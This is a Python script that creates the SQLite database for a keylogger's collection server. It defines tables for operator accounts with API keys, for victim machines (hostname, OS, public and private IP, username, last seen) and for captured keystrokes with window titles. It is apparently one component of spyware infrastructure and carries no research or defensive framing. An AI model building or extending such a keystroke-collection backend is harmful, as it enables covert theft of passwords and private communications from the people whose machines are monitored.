import pkgutil
import sys

# Fix for Python 3.14 compatibility
if not hasattr(pkgutil, 'get_loader'):
    pkgutil.get_loader = lambda name: __import__(name).__loader__

from flask import Flask
from flask_sqlalchemy import SQLAlchemy
from datetime import datetime
import uuid

# Create a minimal app to create tables
app = Flask(__name__)
app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:///keylogger.db'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False
db = SQLAlchemy(app)

# Define models directly in this script
class User(db.Model):
    __tablename__ = 'users'
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String(80), unique=True, nullable=False)
    password = db.Column(db.String(200), nullable=False)
    api_key = db.Column(db.String(64), unique=True)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)

class Client(db.Model):
    __tablename__ = 'clients'
    id = db.Column(db.Integer, primary_key=True)
    client_id = db.Column(db.String(100), unique=True, nullable=False)
    hostname = db.Column(db.String(100))
    os_version = db.Column(db.String(200))
    public_ip = db.Column(db.String(50))
    private_ip = db.Column(db.String(50))
    username = db.Column(db.String(100))
    last_seen = db.Column(db.DateTime, default=datetime.utcnow)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)

class Keystroke(db.Model):
    __tablename__ = 'keystrokes'
    id = db.Column(db.Integer, primary_key=True)
    client_id = db.Column(db.String(100), nullable=False)
    keystrokes = db.Column(db.Text, nullable=False)
    window_title = db.Column(db.String(200))
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

# Create all tables
with app.app_context():
    db.create_all()
    print("✓ Database tables created successfully!")
    
    # Verify
    import sqlite3
    conn = sqlite3.connect('keylogger.db')
    c = conn.cursor()
    c.execute("SELECT name FROM sqlite_master WHERE type='table';")
    tables = [row[0] for row in c.fetchall()]
    print(f"✓ Tables created: {tables}")
    conn.close()